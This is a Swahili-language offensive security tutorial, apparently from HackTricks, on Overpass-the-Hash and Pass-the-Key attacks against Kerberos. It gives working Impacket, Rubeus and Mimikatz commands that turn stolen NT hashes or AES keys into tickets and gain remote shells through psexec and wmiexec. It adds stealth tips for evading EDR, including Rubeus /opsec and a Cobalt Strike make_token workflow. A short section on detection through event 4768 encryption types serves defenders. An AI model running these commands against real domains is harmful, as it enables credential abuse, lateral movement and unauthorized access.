# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Kuhusu Kupitisha Hashi/Kupitisha Ufunguo

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>Kuvuka Hashi/Kupitisha Ufunguo (PTK)

Shambulio la **Overpass The Hash/Pass The Key (PTK)** limeundwa kwa mazingira ambamo itifaki ya jadi ya NTLM imewekewa vikwazo, na uthibitishaji wa Kerberos ndio unaotumika zaidi. Shambulio hili hutumia heshi ya NT au funguo za AES za mtumiaji kuomba tiketi za Kerberos, na hivyo kuwezesha ufikiaji usioidhinishwa wa rasilimali ndani ya mtandao.

Kwa usahihi zaidi:

- **Over-Pass-the-Hash** kwa kawaida humaanisha kubadilisha **heshi ya NT** kuwa TGT ya Kerberos kupitia ufunguo wa Kerberos wa **RC4-HMAC** .
- **Pass-the-Key** ni toleo la jumla zaidi ambapo tayari una ufunguo wa Kerberos kama vile **AES128/AES256** , kisha unaomba TGT moja kwa moja kwa kuutumia.

Tofauti hii ni muhimu katika mazingira yaliyolindwa kwa ukali: ikiwa **RC4 imezimwa** au haitumiki tena kama chaguo-msingi na KDC, **heshi ya NT pekee haitoshi** na unahitaji **ufunguo wa AES** (au nenosiri lisilosimbwa ili kuuzalisha).

Ili kutekeleza shambulio hili, hatua ya kwanza ni kupata heshi ya NTLM au nenosiri la akaunti ya mtumiaji anayelengwa. Baada ya kupata taarifa hii, TGT (Tiketi ya Kutoa Tiketi) ya akaunti hiyo inaweza kupatikana, na hivyo kumwezesha mshambuliaji kufikia huduma au mashine ambazo mtumiaji huyo ana ruhusa ya kuzitumia.

Mchakato unaweza kuanzishwa kwa amri zifuatazo:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Kwa hali zinazohitaji AES256, chaguo la `-aesKey [AES key]` linaweza kutumiwa:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` pia inasaidia kuomba **tiketi ya huduma moja kwa moja kupitia AS-REQ** kwa `-service <SPN>`, jambo linaloweza kusaidia unapohitaji tiketi ya SPN mahususi bila TGS-REQ ya ziada:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Zaidi ya hayo, tiketi iliyopatikana inaweza kutumiwa na zana mbalimbali, zikiwemo `smbexec.py` au `wmiexec.py`, na hivyo kupanua wigo wa shambulio.

Matatizo kama vile _PyAsn1Error_ au _KDC cannot find the name_ kwa kawaida hutatuliwa kwa kusasisha maktaba ya Impacket au kutumia jina la mpangishaji badala ya anwani ya IP, ili kuhakikisha uoanifu na KDC ya Kerberos.

Mlolongo mbadala wa amri unaotumia Rubeus.exe unaonyesha kipengele kingine cha mbinu hii:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Mbinu hii inafanana na njia ya **Pass the Key** , ikilenga kuchukua na kutumia tiketi moja kwa moja kwa madhumuni ya uthibitishaji. Kiutendaji:

- `Rubeus asktgt` hutuma **AS-REQ/AS-REP ghafi za Kerberos** yenyewe na **haihitaji** haki za msimamizi, isipokuwa unapotaka kulenga kipindi kingine cha kuingia kwa kutumia `/luid` au kuunda kipindi tofauti kwa kutumia `/createnetonly`.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` hubandika nyenzo za vitambulisho kwenye kipindi cha kuingia, na kwa hiyo **hugusa LSASS**, jambo ambalo kwa kawaida huhitaji haki za msimamizi wa ndani au `SYSTEM` na huonekana zaidi kwa mifumo ya EDR.

Mifano ya kutumia Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Ili kuzingatia usalama wa kiutendaji na kutumia AES256, amri ifuatayo inaweza kutumiwa:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` ni muhimu kwa sababu trafiki inayozalishwa na Rubeus hutofautiana kidogo na Kerberos asilia ya Windows. Pia kumbuka kuwa `/opsec` imekusudiwa kwa trafiki ya **AES256** ; kuitumia na RC4 kwa kawaida huhitaji `/force`, jambo linalopunguza manufaa yake kwa kiasi kikubwa kwa sababu **RC4 katika vikoa vya kisasa yenyewe ni ishara dhahiri**.

## <span class="translation-source-anchor" id="detection-notes"></span>Maelezo kuhusu ugunduzi

Kila ombi la TGT huzalisha **tukio la `4768`** kwenye DC. Katika matoleo ya sasa ya Windows, tukio hili lina sehemu zenye taarifa muhimu zaidi kuliko zinavyotajwa katika maelezo ya zamani:

- `TicketEncryptionType` hukuonyesha aina ya usimbaji iliyotumiwa kwa TGT iliyotolewa. Thamani za kawaida ni `0x17` kwa **RC4-HMAC**, `0x11` kwa **AES128**, na `0x12` kwa **AES256**.<sup>[[3]](#references)</sup>
- Matukio yaliyosasishwa pia huonyesha `SessionKeyEncryptionType`, `PreAuthEncryptionType`, na aina za usimbaji fiche zilizotangazwa na mteja, jambo linalosaidia kutofautisha **utegemezi halisi wa RC4** na kuchanganya na mipangilio chaguomsingi ya zamani.
- Kuona `0x17` katika mazingira ya kisasa ni kidokezo kizuri kwamba akaunti, seva pangishi, au njia ya akiba ya KDC bado inaruhusu RC4 na kwa hivyo hurahisisha zaidi kutumia Over-Pass-the-Hash inayotegemea heshi ya NT.

Microsoft imekuwa ikipunguza hatua kwa hatua tabia ya kutumia RC4 kama chaguomsingi tangu masasisho ya uimarishaji wa Kerberos ya Novemba 2022, na mwongozo wa sasa uliochapishwa ni **kuondoa RC4 kama aina ya usimbaji fiche inayochukuliwa kuwa chaguomsingi kwa vidhibiti vya kikoa vya AD kufikia mwisho wa Q2 2026**. Kwa mtazamo wa mashambulizi, hii inamaanisha kuwa **Pass-the-Key kwa kutumia AES** inazidi kuwa njia inayotegemewa, huku **OpTH ya heshi ya NT pekee** ya kawaida ikiendelea kushindwa mara nyingi zaidi katika mazingira yaliyofanyiwa uimarishaji.<sup>[[3]](#references)</sup>

Kwa maelezo zaidi kuhusu aina za usimbaji fiche za Kerberos na tabia zinazohusiana na tiketi, angalia:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Toleo fiche zaidi

> [!WARNING]
> Kila kipindi cha kuingia kinaweza kuwa na TGT moja tu inayotumika kwa wakati mmoja, kwa hivyo kuwa mwangalifu.

1. Unda kipindi kipya cha kuingia ukitumia **`make_token`** kutoka Cobalt Strike.
2. Kisha, tumia Rubeus kutengeneza TGT ya kipindi kipya cha kuingia bila kuathiri kipindi kilichopo.

Unaweza kupata utengano sawa kwa kutumia Rubeus yenyewe kupitia kipindi cha muda cha **aina ya kuingia 9** :

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Hii huepusha kubatilisha TGT ya kipindi cha sasa na kwa kawaida ni salama zaidi kuliko kuingiza tiketi kwenye kipindi chako cha sasa cha kuingia.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Tarlogic - Kerberos (II): Jinsi ya kushambulia Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (hazina ya GitHub)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Gundua na Urekebishe Matumizi ya RC4 katika Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

